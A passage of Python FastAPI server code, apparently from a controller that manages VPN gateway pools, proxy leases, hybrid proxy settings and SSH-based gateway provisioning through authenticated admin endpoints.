                _save_broker_leases_locked()
        multi = len(_resolve_gw_pool()) > 1
        for lid, gurl in to_rel:
            if gurl == "hybrid:dataimpulse" or lid.startswith("di_"):
                continue
            with contextlib.suppress(Exception):
                if multi and gurl:
                    tu, tt = _lookup_gw_creds(gurl)
                    await _gw_http_call("POST", "/release", {"lease_id": lid}, timeout_s=10.0, gw_url_override=tu, gw_tok_override=tt)
                else:
                    await _gw_http_call("POST", "/release", {"lease_id": lid}, timeout_s=10.0)
        return len(to_rel)

    @app.get("/api/v1/vpn/gateway", dependencies=[Depends(require_owner_auth)])
    async def get_vpn_gateway_status():
        async def _attach_hybrid(payload: dict) -> dict:
            now_w = time.time()
            async with broker_lock:
                _prune_expired_broker_leases_locked(now_w)
                if payload.get("ok") and int(payload.get("max_slots") or 0) > 0:
                    _update_gw_cap_locked(int(payload.get("max_slots") or 0), int(payload.get("active_slots") or 0), now_w)
                payload["hybrid"] = _hybrid_public_view_locked()
                ls_list = list(payload.get("leases") or [])
                by_lid = {str(x.get("lease_id") or ""): x for x in ls_list if isinstance(x, dict) and x.get("lease_id")}
                for hlid, hrec in active_broker_leases.items():
                    hmode = str(hrec.get("mode") or "vpn")
                    if hmode == "dataimpulse":
                        c_tag = "[BYOP]" if hrec.get("own_proxy") else "[DI]"
                        ls_list.append({
                            "lease_id": hlid,
                            "client": f"{c_tag} {hrec.get('owner')}:{hrec.get('vps_id')}",
                            "tenant": hrec.get("owner"),
                            "count": int(hrec.get("count") or 0),
                            "active_proxies": int(hrec.get("count") or 0),
                            "slots": [],
                            "rem_ttl_s": max(0, int(float(hrec.get("expires_at") or 0.0) - now_w)),
                            "mode": "dataimpulse",
                            "own_proxy": bool(hrec.get("own_proxy")),
                            "gateway_url": "vip:byop" if hrec.get("own_proxy") else "hybrid:dataimpulse",
                        })
                    elif hmode == "hybrid":
                        vcnt = _lease_vpn_count(hrec)
                        dcnt = _lease_di_count(hrec)
                        if hlid in by_lid:
                            by_lid[hlid]["mode"] = "hybrid"
                            by_lid[hlid]["vpn_count"] = vcnt
                            by_lid[hlid]["di_count"] = dcnt
                            by_lid[hlid]["count"] = vcnt + dcnt
                            by_lid[hlid]["active_proxies"] = vcnt + dcnt
                        else:
                            ls_list.append({
                                "lease_id": hlid,
                                "client": f"[HYB] {hrec.get('owner')}:{hrec.get('vps_id')}",
                                "tenant": hrec.get("owner"),
                                "count": vcnt + dcnt,
                                "vpn_count": vcnt,
                                "di_count": dcnt,
                                "active_proxies": vcnt + dcnt,
                                "slots": [],
                                "rem_ttl_s": max(0, int(float(hrec.get("expires_at") or 0.0) - now_w)),
                                "mode": "hybrid",
                                "gateway_url": str(hrec.get("gw_url") or ""),
                            })
                payload["leases"] = ls_list
            return payload

        pool = _resolve_gw_pool()
        if not pool:
            gw_url, _ = _resolve_gw_cfg()
            return await _attach_hybrid({
                "ok": True,
                "configured": False,
                "mode": "proxy_only",
                "gateway_url": gw_url,
                "gateways": [],
                "slots_used": 0,
                "max_slots": 0,
                "active_slots": 0,
                "providers": [],
                "leases": [],
                "logs": _merge_gw_logs([]),
            })

        def _apply_expiry(payload: dict) -> None:
            now_w = time.time()
            for prov_row in payload.get("providers") or []:
                if not isinstance(prov_row, dict):
                    continue
                pname = str(prov_row.get("provider") or "").strip().lower()
                exp_v = exp_snap.get(pname)
                if exp_v and exp_v > 0:
                    prov_row["expires_at"] = exp_v
                    prov_row["rem_expire_s"] = round(exp_v - now_w, 1)
            payload["provider_expiry"] = exp_snap

        async with vpn_expiry_lock:
            exp_snap = dict(vpn_provider_expiry)

        if len(pool) == 1:
            gw_url, gw_tok = pool[0]["url"], pool[0]["token"]
            def _fetch() -> dict:
                import json as _json
                req = urllib.request.Request(
                    f"{gw_url}/status",
                    headers={"Authorization": f"Bearer {gw_tok}"},
                )
                with urllib.request.urlopen(req, timeout=2.0) as r:
                    return _json.loads(r.read().decode("utf-8", "replace"))
            try:
                if getattr(app.state, "gw_http_call", None) is not None:
                    sc, data = await _gw_http_call("GET", "/status", None, timeout_s=2.0, retries=1)
                    if sc != 200 or not isinstance(data, dict):
                        raise RuntimeError(f"HTTP {sc}")
                else:
                    data = await asyncio.to_thread(_fetch)
                data["configured"] = True
                data["gateway_url"] = gw_url
                data["gateways"] = [{"url": gw_url, "ok": bool(data.get("ok")), "active_slots": int(data.get("active_slots") or 0), "max_slots": int(data.get("max_slots") or 0)}]
                data["logs"] = _merge_gw_logs(data.get("logs") or [])
                _apply_expiry(data)
                return await _attach_hybrid(data)
            except Exception as exc:
                err_txt = re.sub(r"Bearer\s+\S+", "Bearer ***", str(exc)[:110], flags=re.IGNORECASE)
                err_txt = re.sub(r"[^/\s:@]+:[^/\s@]+@", "***@", err_txt)
                cur_err = [{"ts": int(time.time()), "lvl": "ERR", "msg": f"Induk->GW GET /status: {err_txt}"}]
                if gw_call_errors and "GET /status:" in str(gw_call_errors[-1].get("msg") or ""):
                    cur_err = []
                return await _attach_hybrid({"ok": False, "configured": True, "gateway_url": gw_url, "error": str(exc)[:120], "gateways": [{"url": gw_url, "ok": False, "active_slots": 0, "max_slots": 0, "error": str(exc)[:120]}], "leases": [], "logs": _merge_gw_logs(cur_err)})

        results = await _fetch_pool_statuses(pool, timeout_s=2.5)
        gw_rows: list[dict] = []
        prov_map: dict[str, dict] = {}
        leases_all: list[dict] = []
        logs_all: list[dict] = []
        act_tot = max_tot = cfg_tot = uniq_tot = fresh_tot = cd_tot = blk_tot = 0
        uptimes: list[float] = []
        any_ok = False
        for g, sc, st in results:
            g_ok = 200 <= sc < 300 and bool(st.get("ok"))
            row = {
                "url": g["url"],
                "ok": g_ok,
                "active_slots": int(st.get("active_slots") or 0) if g_ok else 0,
                "max_slots": int(st.get("max_slots") or 0) if g_ok else 0,
            }
            if not g_ok:
                row["error"] = str(st.get("error") or f"HTTP {sc}")[:120]
                gw_rows.append(row)
                continue
            any_ok = True
            gw_rows.append(row)
            act_tot += row["active_slots"]
            max_tot += row["max_slots"]
            cfg_tot += int(st.get("total_configs") or 0)
            uniq_tot += int(st.get("unique_configs") or 0)
            fresh_tot += int(st.get("fresh_configs") or 0)
            cd_tot += int(st.get("cooldown_configs") or 0)
            blk_tot += int(st.get("waf_blocked_configs") or 0)
            if st.get("uptime_s") is not None:
                uptimes.append(float(st.get("uptime_s") or 0.0))
            for pr in st.get("providers") or []:
                if not isinstance(pr, dict):
                    continue
                pn = str(pr.get("provider") or "").strip().lower()
                if not pn:
                    continue
                agg = prov_map.setdefault(pn, {"provider": pn, "active": 0, "cap": 0, "ready": 0, "total": 0, "blocked_405": 0, "next_cd_s": 0.0})
                agg["active"] += int(pr.get("active") or 0)
                agg["cap"] += int(pr.get("cap") or 0)
                agg["ready"] += int(pr.get("ready") or 0)
                agg["total"] += int(pr.get("total") or 0)
                agg["blocked_405"] += int(pr.get("blocked_405") or 0)
                ncd = float(pr.get("next_cd_s") or 0.0)
                if ncd > 0 and (agg["next_cd_s"] <= 0 or ncd < agg["next_cd_s"]):
                    agg["next_cd_s"] = ncd
            for ls in st.get("leases") or []:
                if isinstance(ls, dict):
                    lcopy = dict(ls)
                    lcopy["gateway_url"] = g["url"]
                    leases_all.append(lcopy)
            netloc = urlparse(g["url"]).netloc or g["url"]
            for lg in st.get("logs") or []:
                if isinstance(lg, dict) and lg.get("msg"):
                    lcopy = dict(lg)
                    lcopy["msg"] = f"[{netloc}] {lcopy['msg']}"
                    logs_all.append(lcopy)
        out = {
            "ok": any_ok,
            "configured": True,
            "gateway_url": pool[0]["url"],
            "gateways": gw_rows,
            "active_slots": act_tot,
            "max_slots": max_tot,
            "total_configs": cfg_tot,
            "unique_configs": uniq_tot,
            "fresh_configs": fresh_tot,
            "cooldown_configs": cd_tot,
            "waf_blocked_configs": blk_tot,
            "uptime_s": min(uptimes) if uptimes else 0.0,
            "providers": [prov_map[k] for k in sorted(prov_map)],
            "leases": leases_all,
            "logs": _merge_gw_logs(logs_all),
        }
        _apply_expiry(out)
        return await _attach_hybrid(out)

    @app.get("/api/v1/vpn/hybrid", dependencies=[Depends(require_owner_auth)])
    async def get_vpn_hybrid():
        async with broker_lock:
            _prune_expired_broker_leases_locked(time.time())
            return {"ok": True, **_hybrid_public_view_locked()}

    @app.post("/api/v1/vpn/hybrid", dependencies=[Depends(require_owner_auth)])
    async def set_vpn_hybrid(body: HybridProxyBody):
        rm: str | None = None
        if body.region_mode is not None:
            rm = str(body.region_mode).strip().lower()
            if rm not in ("all", "sea"):
                raise HTTPException(status_code=400, detail="region_mode must be 'all' or 'sea'")
        pr: str | None = None
        if body.protocol is not None:
            pr = str(body.protocol).strip().lower()
            if pr not in _VALID_PROXY_PROTOCOLS:
                raise HTTPException(status_code=400, detail="protocol must be 'auto', 'socks5', 'http', or 'https'")
        cleaned_pins: list[str] | None = None
        if body.proxy_only_vps is not None:
            cleaned_pins = []
            seen_pins: set[str] = set()
            for raw_v in body.proxy_only_vps:
                sv = str(raw_v or "").strip()
                if sv:
                    _validate_safe_id(sv, "vps_id")
                    if sv not in seen_pins:
                        seen_pins.add(sv)
                        cleaned_pins.append(sv)
        async with broker_lock:
            if body.enabled is not None:
                hybrid_cfg["enabled"] = bool(body.enabled)
            if body.max_vpn_slots is not None:
                hybrid_cfg["max_vpn_slots"] = int(body.max_vpn_slots)
            if body.per_node_vpn_pct is not None:
                hybrid_cfg["per_node_vpn_pct"] = int(body.per_node_vpn_pct)
            if body.quota_limit_gb is not None:
                hybrid_cfg["quota_limit_gb"] = round(float(body.quota_limit_gb), 4)
            if body.plan_limit_mbps is not None:
                hybrid_cfg["plan_limit_mbps"] = round(float(body.plan_limit_mbps), 2)
            if rm is not None:
                hybrid_cfg["region_mode"] = rm
            if pr is not None:
                hybrid_cfg["protocol"] = pr
            if cleaned_pins is not None:
                hybrid_cfg["proxy_only_vps"] = cleaned_pins
            if body.clear_proxies:
                hybrid_cfg["proxies"] = []
            elif body.proxies_text is not None and body.proxies_text.strip():
                parsed = []
                seen_p = set()
                eff_proto = pr if pr is not None else str(hybrid_cfg.get("protocol") or "socks5").strip().lower()
                def_scheme_h = eff_proto if eff_proto in ("http", "https", "socks5") else "http"
                for ln in body.proxies_text.splitlines():
                    u = _parse_hybrid_proxy_line(ln, default_scheme=def_scheme_h)
                    if u and u not in seen_p:
                        seen_p.add(u)
                        parsed.append(u)
                if not parsed:
                    raise HTTPException(
                        status_code=400,
                        detail="No valid proxy lines (use host:port:user:pass, user:pass@host:port, user:pass:host:port, host:port, or http/https/socks5:// URL)",
                    )
                hybrid_cfg["proxies"] = parsed
            if body.api_token is not None and body.api_token.strip():
                hybrid_cfg["api_token"] = body.api_token.strip()
            if body.reset_traffic:
                hybrid_cfg["used_bytes_tx"] = 0
                hybrid_cfg["used_bytes_rx"] = 0
                hybrid_cfg["per_vps_bytes"] = {}
                hybrid_cfg["reset_at"] = time.time()
                hybrid_cfg["alert_80_sent"] = False
                hybrid_cfg["alert_100_sent"] = False
                _hybrid_bw_samples.clear()
                _bw_alert_state["last_ts"] = 0.0
            else:
                lim_b = int(float(hybrid_cfg.get("quota_limit_gb") or 0.0) * 1_000_000_000)
                tot_b = int(hybrid_cfg.get("used_bytes_tx") or 0) + int(hybrid_cfg.get("used_bytes_rx") or 0)
                if lim_b <= 0 or tot_b < lim_b:
                    hybrid_cfg["alert_100_sent"] = False
                if lim_b <= 0 or tot_b < int(lim_b * 0.8):
                    hybrid_cfg["alert_80_sent"] = False
            _save_hybrid_cfg_locked(force=True)
            return {"ok": True, **_hybrid_public_view_locked()}

    async def _build_vip_proxy_view(target_u: str, target_rec: dict, cfg: dict) -> dict:
        used_vps = await db.count_nodes(target_u)
        async with broker_lock:
            _prune_expired_broker_leases_locked(time.time())
            vip_leases = [v for v in active_broker_leases.values() if v.get("owner") == target_u]
            act_leases = len(vip_leases)
            act_slots = sum(int(v.get("count") or 0) for v in vip_leases)
        proxies = list(cfg.get("proxies") or [])
        return {
            "ok": True,
            "username": target_u,
            "proxy_count": len(proxies),
            "proxies_masked": [_mask_hybrid_proxy(u) for u in proxies[:20]],
            "protocol": str(cfg.get("protocol") or "socks5"),
            "region_mode": str(cfg.get("region_mode") or "all"),
            "max_vps": int(target_rec.get("max_vps") or 0),
            "used_vps": used_vps,
            "max_vpn_slots": int(target_rec.get("max_vpn_slots") or 0),
            "active_leases": act_leases,
            "active_slots": act_slots,
        }

    @app.get("/api/v1/vip/proxy")
    async def get_vip_proxy(username: str | None = None, user: dict = Depends(require_ui_auth)):
        if _is_owner(user) and username and username.strip():
            target_u = username.strip()
            target_rec = await db.get_user(target_u)
            if target_rec is None:
                raise HTTPException(status_code=404, detail="User not found")
        else:
            target_u = str(user["username"])
            target_rec = await db.get_user(target_u) or user
        cfg = await db.get_user_proxy_cfg(target_u)
        return await _build_vip_proxy_view(target_u, target_rec, cfg)

    @app.post("/api/v1/vip/proxy")
    async def set_vip_proxy(body: VipProxyBody, user: dict = Depends(require_ui_auth)):
        proto = str(body.protocol or "").strip().lower()
        if proto not in _VALID_PROXY_PROTOCOLS:
            raise HTTPException(status_code=400, detail="protocol must be 'auto', 'socks5', 'http', or 'https'")
        reg = str(body.region_mode or "").strip().lower()
        if reg not in ("all", "sea"):
            raise HTTPException(status_code=400, detail="region_mode must be 'all' or 'sea'")
        if _is_owner(user) and body.username and body.username.strip():
            target_u = body.username.strip()
            target_rec = await db.get_user(target_u)
            if target_rec is None:
                raise HTTPException(status_code=404, detail="User not found")
        else:
            target_u = str(user["username"])
            target_rec = await db.get_user(target_u) or user
        cur_cfg = await db.get_user_proxy_cfg(target_u)
        new_proxies = list(cur_cfg.get("proxies") or [])
        if body.clear_proxies:
            new_proxies = []
        elif body.proxies_text is not None and body.proxies_text.strip():
            parsed: list[str] = []
            seen_p: set[str] = set()
            def_scheme_v = proto if proto in ("http", "https", "socks5") else "http"
            for ln in body.proxies_text.splitlines():
                u = _parse_hybrid_proxy_line(ln, default_scheme=def_scheme_v)
                if u and u not in seen_p:
                    seen_p.add(u)
                    parsed.append(u)
            if not parsed:
                raise HTTPException(
                    status_code=400,
                    detail="No valid proxy lines (use host:port:user:pass, user:pass@host:port, user:pass:host:port, host:port, or http/https/socks5:// URL)",
                )
            new_proxies = parsed
        saved = await db.set_user_proxy_cfg(target_u, {"proxies": new_proxies, "protocol": proto, "region_mode": reg})
        if saved is None:
            raise HTTPException(status_code=404, detail="User not found")
        return await _build_vip_proxy_view(target_u, target_rec, saved)

    @app.post("/api/v1/vpn/gateway/expiry", dependencies=[Depends(require_owner_auth)])
    async def set_vpn_provider_expiry(body: GatewayProviderExpiryBody):
        prov = (body.provider or "").strip().lower()
        if not _PROVIDER_NAME_PAT.match(prov):
            raise HTTPException(status_code=400, detail="Invalid provider name")
        exp_val: float | None
        if body.days is not None:
            exp_val = None if body.days <= 0 else round(time.time() + float(body.days) * 86400.0, 1)
        elif body.expires_at is None or body.expires_at <= 0:
            exp_val = None
        else:
            exp_val = round(float(body.expires_at), 1)
        async with vpn_expiry_lock:
            if exp_val is None:
                vpn_provider_expiry.pop(prov, None)
            else:
                vpn_provider_expiry[prov] = exp_val
            _save_vpn_expiry_locked()
            snap = dict(vpn_provider_expiry)
        return {"ok": True, "provider": prov, "expires_at": exp_val, "provider_expiry": snap}

    async def _probe_gw_status(gw_url: str, gw_tok: str) -> None:
        custom_fn = getattr(app.state, "gw_http_call", None)
        if custom_fn is not None:
            st, gw_st = await custom_fn("GET", f"{gw_url}/status", {"token": gw_tok}, timeout_s=6.0)
            if st != 200 or not gw_st.get("ok"):
                raise HTTPException(status_code=502, detail=f"Gateway probe failed ({st})")
            return

        def _probe() -> tuple[int, dict]:
            class _NoRedirect(urllib.request.HTTPRedirectHandler):
                def redirect_request(self, req, fp, code, msg, headers, newurl):
                    return None

            opener = urllib.request.build_opener(_NoRedirect())
            req = urllib.request.Request(f"{gw_url}/status", headers={"Authorization": f"Bearer {gw_tok}"})
            with opener.open(req, timeout=6.0) as r:
                return int(getattr(r, "status", 200)), json.loads(r.read().decode("utf-8", "replace"))

        try:
            st, gw_st = await asyncio.to_thread(_probe)
            if st != 200 or not gw_st.get("ok"):
                raise HTTPException(status_code=502, detail=f"Gateway probe returned status {st}")
        except HTTPException:
            raise
        except Exception as exc:
            raise HTTPException(status_code=502, detail=f"New gateway unreachable: {str(exc)[:120]}") from exc

    async def _decommission_old_gateway(old_url: str, old_tok: str, new_url: str) -> str:
        o_url = (old_url or "").strip().rstrip("/")
        n_url = (new_url or "").strip().rstrip("/")
        if not o_url or not old_tok or o_url == n_url:
            return "skipped"
        custom_fn = getattr(app.state, "gw_http_call", None)
        if custom_fn is not None:
            try:
                st, _ = await custom_fn("POST", f"{o_url}/decommission", {"token": old_tok}, timeout_s=6.0)
                if st == 200:
                    return "decommissioned"
                if st == 404:
                    rs, _ = await custom_fn("POST", f"{o_url}/release", {"token": old_tok, "all": True}, timeout_s=6.0)
                    return "released" if rs == 200 else "unreachable"
                return "unreachable"
            except Exception:
                return "unreachable"

        def _req(method: str, path: str, body_dict: dict | None = None) -> tuple[int, dict]:
            class _NoRedirect(urllib.request.HTTPRedirectHandler):
                def redirect_request(self, req, fp, code, msg, headers, newurl):
                    return None

            opener = urllib.request.build_opener(_NoRedirect())
            raw = json.dumps(body_dict).encode("utf-8") if body_dict is not None else b""
            hdrs = {"Authorization": f"Bearer {old_tok}"}
            if body_dict is not None:
                hdrs["Content-Type"] = "application/json"
            req = urllib.request.Request(f"{o_url}{path}", data=raw, headers=hdrs, method=method)
            try:
                with opener.open(req, timeout=6.0) as r:
                    return int(getattr(r, "status", 200)), json.loads(r.read().decode("utf-8", "replace"))
            except urllib.error.HTTPError as he:
                return int(he.code), {}

        def _run_sync() -> str:
            st, _ = _req("POST", "/decommission")
            if st == 200:
                return "decommissioned"
            if st == 404:
                sc_s, st_d = _req("GET", "/status")
                if sc_s == 200 and isinstance(st_d, dict):
                    for ls in st_d.get("leases") or []:
                        lid = str(ls.get("lease_id") or "").strip()
                        if lid:
                            with contextlib.suppress(Exception):
                                _req("POST", "/release", {"lease_id": lid})
                    return "released"
            return "unreachable"

        try:
            return await asyncio.to_thread(_run_sync)
        except Exception:
            return "unreachable"

    @app.post("/api/v1/vpn/gateway/switch", dependencies=[Depends(require_owner_auth)])
    async def switch_vpn_gateway(body: SwitchGatewayBody):
        clean_url = (body.gateway_url or "").strip().rstrip("/")
        parsed_gw = urlparse(clean_url)
        if (
            not clean_url.startswith(("http://", "https://"))
            or any(ch.isspace() or ord(ch) < 32 for ch in clean_url)
            or not parsed_gw.netloc
        ):
            raise HTTPException(status_code=400, detail="Invalid gateway_url (must be http:// or https://)")
        try:
            gw_ip = ipaddress.ip_address((parsed_gw.hostname or "").strip("[]"))
            if gw_ip.is_link_local:
                raise HTTPException(status_code=400, detail="Link-local gateway_url is forbidden")
        except ValueError:
            pass
        prev_pool = _resolve_gw_pool(loopback=False)
        prev_url, prev_tok = _resolve_gw_cfg(loopback=False)
        prev_targets = prev_pool or ([{"url": prev_url, "token": prev_tok}] if prev_url and prev_tok else [])
        eff_tok = (body.gateway_token or prev_tok or "").strip()
        if not eff_tok:
            raise HTTPException(status_code=400, detail="gateway_token required")
        if any(ch.isspace() or ord(ch) < 32 for ch in eff_tok):
            raise HTTPException(status_code=400, detail="Invalid gateway_token")
        if body.verify:
            await _probe_gw_status(clean_url, eff_tok)
        _persist_gw_cfg(clean_url, eff_tok)
        async with broker_lock:
            for drop_lid in [k for k, v in active_broker_leases.items() if v.get("mode") != "dataimpulse"]:
                _pop_broker_lease_locked(drop_lid)
            _gw_cap_cache["updated_at"] = 0.0
            _save_broker_leases_locked()
        broker_reconcile_state["last_t"] = 0.0
        old_statuses: list[str] = []
        seen_old: set[str] = set()
        for pg in prev_targets:
            ou = str(pg.get("url") or "").strip().rstrip("/")
            ot = str(pg.get("token") or "").strip()
            if not ou or ou == clean_url or ou in seen_old:
                continue
            seen_old.add(ou)
            old_statuses.append(await _decommission_old_gateway(ou, ot, clean_url))
        if any(s == "decommissioned" for s in old_statuses):
            old_status = "decommissioned"
        elif any(s == "released" for s in old_statuses):
            old_status = "released"
        elif old_statuses:
            old_status = old_statuses[0]
        else:
            old_status = "skipped"
        return {"ok": True, "gateway_url": clean_url, "old_gateway_decommission": old_status}

    @app.post("/api/v1/vpn/gateway/add", dependencies=[Depends(require_owner_auth)])
    async def add_vpn_gateway(body: SwitchGatewayBody):
        clean_url = (body.gateway_url or "").strip().rstrip("/")
        parsed_gw = urlparse(clean_url)
        if (
            not clean_url.startswith(("http://", "https://"))
            or any(ch.isspace() or ord(ch) < 32 for ch in clean_url)
            or not parsed_gw.netloc
        ):
            raise HTTPException(status_code=400, detail="Invalid gateway_url (must be http:// or https://)")
        try:
            gw_ip = ipaddress.ip_address((parsed_gw.hostname or "").strip("[]"))
            if gw_ip.is_link_local:
                raise HTTPException(status_code=400, detail="Link-local gateway_url is forbidden")
        except ValueError:
            pass
        _, prev_tok = _resolve_gw_cfg()
        eff_tok = (body.gateway_token or prev_tok or "").strip()
        if not eff_tok:
            raise HTTPException(status_code=400, detail="gateway_token required")
        if any(ch.isspace() or ord(ch) < 32 for ch in eff_tok):
            raise HTTPException(status_code=400, detail="Invalid gateway_token")
        if body.verify:
            await _probe_gw_status(clean_url, eff_tok)
        pool = _resolve_gw_pool(loopback=False)
        for item in pool:
            if item["url"] == clean_url:
                item["token"] = eff_tok
                break
        else:
            pool.append({"url": clean_url, "token": eff_tok})
        _persist_gw_pool(pool)
        return {"ok": True, "gateway_url": clean_url, "gateways": [g["url"] for g in pool], "count": len(pool)}

    @app.post("/api/v1/vpn/gateway/remove", dependencies=[Depends(require_owner_auth)])
    async def remove_vpn_gateway(body: RemoveGatewayBody):
        clean_url = (body.gateway_url or "").strip().rstrip("/")
        pool = _resolve_gw_pool(loopback=False)
        target = next((g for g in pool if g["url"] == clean_url), None)
        if target is None:
            raise HTTPException(status_code=404, detail="Gateway not found in pool")
        if len(pool) <= 1:
            raise HTTPException(status_code=400, detail="Cannot remove the last active gateway; use /switch instead")
        new_pool = [g for g in pool if g["url"] != clean_url]
        _persist_gw_pool(new_pool)
        async with broker_lock:
            drop_lids = [k for k, v in active_broker_leases.items() if str(v.get("gw_url") or "").rstrip("/") == clean_url]
            for lid in drop_lids:
                _pop_broker_lease_locked(lid)
            _gw_cap_cache["updated_at"] = 0.0
            if drop_lids:
                _save_broker_leases_locked()
        decomm_st = (
            await _decommission_old_gateway(clean_url, target["token"], new_pool[0]["url"])
            if body.decommission
            else "skipped"
        )
        return {"ok": True, "removed": clean_url, "gateways": [g["url"] for g in new_pool], "count": len(new_pool), "decommission": decomm_st}

    @app.post("/api/v1/vpn/gateway/provision", dependencies=[Depends(require_owner_auth)])
    async def provision_vpn_gateway(body: ProvisionGatewayBody):
        clean_host = (body.host or "").strip()
        if not clean_host or any(ch.isspace() or ord(ch) < 32 for ch in clean_host):
            raise HTTPException(status_code=400, detail="Valid gateway host/IP required")
        if not (body.password or "").strip() and not (body.private_key or "").strip():
            raise HTTPException(status_code=400, detail="SSH password or private_key required")
        if body.gateway_token and any(ch.isspace() or ord(ch) < 32 for ch in body.gateway_token.strip()):
            raise HTTPException(status_code=400, detail="Invalid gateway_token")
        if (prov_jobs.get("vpn-gateway") or {}).get("status") == "running":
            raise HTTPException(status_code=409, detail="Gateway provisioning already running")
        backup_tar = os.path.join(base_data, "gw_backup", "ufasvpn_gateway_backup_latest.tar.gz")
        if not os.path.isfile(backup_tar):
            raise HTTPException(status_code=400, detail="Gateway backup archive missing on Induk")

        induk_ip = (os.environ.get("INDUK_SELF_IP") or "").strip()
        if not induk_ip:
            def _fetch_ip() -> str:
                with urllib.request.urlopen(urllib.request.Request("https://api.ipify.org"), timeout=3.0) as r:
                    return r.read().decode("utf-8", "ignore").strip()

            with contextlib.suppress(Exception):
                induk_ip = await asyncio.to_thread(_fetch_ip)

        if len(prov_jobs) >= 64:
            for k in list(prov_jobs.keys())[:32]:
                if prov_jobs[k]["status"] != "running":
                    prov_jobs.pop(k, None)
        pstate = {"status": "running", "lines": []}
        prov_jobs["vpn-gateway"] = pstate

        async def _emit(line: str) -> None:
            pstate["lines"].append(line)
            if len(pstate["lines"]) > 250:
                del pstate["lines"][:-250]
            await hub.broadcast_ui(
                {"type": "provision_log", "vps_id": "vpn-gateway", "line": line},
                owner_user=resolved_user,
                include_owner=True,
            )

        async def _run_gw_prov() -> None:
            try:
                prov_fn = getattr(app.state, "provision_gw_fn", None) or provision_gateway_via_ssh
                res = await prov_fn(
                    host=clean_host,
                    port=body.port,
                    username=(body.username or "root").strip() or "root",
                    password=body.password or None,
                    private_key=body.private_key or None,
                    backup_tar_path=backup_tar,
                    induk_ip=induk_ip,
                    api_port=body.api_port,
                    max_slots=body.max_slots,
                    gw_token=body.gateway_token.strip(),
                    on_log=_emit,
                    known_hosts_path=os.path.join(base_data, "known_hosts"),
                )
                if body.auto_switch:
                    prev_pool = _resolve_gw_pool(loopback=False)
                    prev_url, prev_tok = _resolve_gw_cfg(loopback=False)
                    prev_targets = prev_pool or ([{"url": prev_url, "token": prev_tok}] if prev_url and prev_tok else [])
                    new_url = str(res["gateway_url"]).rstrip("/")
                    new_tok = str(res["gateway_token"]).strip()
                    await _probe_gw_status(new_url, new_tok)
                    _persist_gw_cfg(new_url, new_tok)
                    async with broker_lock:
                        for drop_lid in [k for k, v in active_broker_leases.items() if v.get("mode") != "dataimpulse"]:
                            _pop_broker_lease_locked(drop_lid)
                        _gw_cap_cache["updated_at"] = 0.0
                        _save_broker_leases_locked()
                    broker_reconcile_state["last_t"] = 0.0
                    await _emit(f"[vpn-gateway] Auto-switched Induk gateway -> {new_url} ✓")
                    seen_old_p: set[str] = set()
                    for pg in prev_targets:
                        ou = str(pg.get("url") or "").strip().rstrip("/")
                        ot = str(pg.get("token") or "").strip()
                        if ou and ou != new_url and ou not in seen_old_p:
                            seen_old_p.add(ou)
                            old_status = await _decommission_old_gateway(ou, ot, new_url)
                            await _emit(f"[vpn-gateway] Old gateway {ou}: {old_status}")
                pstate["status"] = "done"
            except asyncio.CancelledError:
                pstate["status"] = "error"
                raise
            except Exception as exc:
                LOG.warning("Gateway provision failed for %s: %s", clean_host, exc)
                await _emit(f"[vpn-gateway] ERROR: {exc}")
                pstate["status"] = "error"

        task = asyncio.create_task(_run_gw_prov())
        ssh_tasks.add(task)
        task.add_done_callback(ssh_tasks.discard)
        return {"ok": True, "vps_id": "vpn-gateway", "status": "PROVISIONING"}

    @app.post("/api/v1/vpn/gateway/release", dependencies=[Depends(require_owner_auth)])
    async def release_vpn_gateway_lease(body: GatewayReleaseBody):
        lid = (body.lease_id or "").strip()
        scope = str(body.scope or "all").strip().lower()
        if scope not in ("all", "vpn", "proxy"):
            scope = "all"
        if not body.all and not lid:
            raise HTTPException(status_code=422, detail="lease_id or all=true is required")
        if lid and (not _VPS_ID_PAT.match(lid) or ".." in lid):
            raise HTTPException(status_code=422, detail=f"Invalid lease_id: {lid!r}")
        if lid and (lid.startswith("di_") or (active_broker_leases.get(lid) or {}).get("mode") == "dataimpulse"):
            async with broker_lock:
                rec_di = _pop_broker_lease_locked(lid)
                if rec_di is not None:
                    _save_broker_leases_locked()
            if rec_di is None:
                raise HTTPException(status_code=404, detail=f"Unknown lease: {lid}")
            return {"ok": True, "released_leases": [lid], "released_slots": int(rec_di.get("count") or 0), "errors": []}

        def _scope_match(k: str, v: dict) -> bool:
            is_di = v.get("mode") == "dataimpulse" or k.startswith("di_")
            if scope == "proxy":
                return is_di or v.get("mode") == "hybrid"
            if scope == "vpn":
                return not is_di
            return True

        pool = _resolve_gw_pool()
        if not pool:
            if body.all:
                async with broker_lock:
                    drop_lids = [k for k, v in active_broker_leases.items() if _scope_match(k, v)]
                    rel_s = sum(int((_pop_broker_lease_locked(dl) or {}).get("count") or 0) for dl in drop_lids)
                    if drop_lids:
                        _save_broker_leases_locked()
                return {"ok": True, "released_leases": drop_lids, "released_slots": rel_s, "errors": []}
            async with broker_lock:
                orphan_rec = _pop_broker_lease_locked(lid)
                if orphan_rec is not None:
                    _save_broker_leases_locked()
            if orphan_rec is not None:
                return {"ok": True, "released_leases": [lid], "released_slots": int(orphan_rec.get("count") or 0), "errors": []}
            raise HTTPException(status_code=400, detail="Gateway not configured")

        def _gw_req(g_url: str, g_tok: str, method: str, path: str, payload: dict | None = None) -> tuple[int, dict]:
            import json as _json
            raw = _json.dumps(payload).encode("utf-8") if payload is not None else None
            hdrs = {"Authorization": f"Bearer {g_tok}"}
            if raw is not None:
                hdrs["Content-Type"] = "application/json"
            req = urllib.request.Request(f"{g_url}{path}", data=raw, headers=hdrs, method=method)
            try:
                with urllib.request.urlopen(req, timeout=5.0) as r:
                    return r.status, _json.loads(r.read().decode("utf-8", "replace"))
            except urllib.error.HTTPError as he:
                txt = he.read().decode("utf-8", "replace")
                try:
                    return he.code, _json.loads(txt)
                except Exception:
                    return he.code, {"ok": False, "error": txt[:120]}
            except (urllib.error.URLError, TimeoutError, OSError) as exc:
                return 502, {"ok": False, "error": str(exc)[:120]}

        async with broker_lock:
            known_gw = str((active_broker_leases.get(lid) or {}).get("gw_url") or "").rstrip("/") if lid else ""
            hybrid_lids = {k for k, v in active_broker_leases.items() if v.get("mode") == "hybrid"}
        failed_lids: set[str] = set()

        def _release_sync() -> dict:
            released_leases: list[str] = []
            released_slots = 0
            errors: list[str] = []
            if body.all:
                if scope == "proxy" and not hybrid_lids:
                    return {"ok": True, "released_leases": [], "released_slots": 0, "errors": []}
                for g in pool:
                    sc, st = _gw_req(g["url"], g["token"], "GET", "/status")
                    if sc != 200 or not isinstance(st, dict):
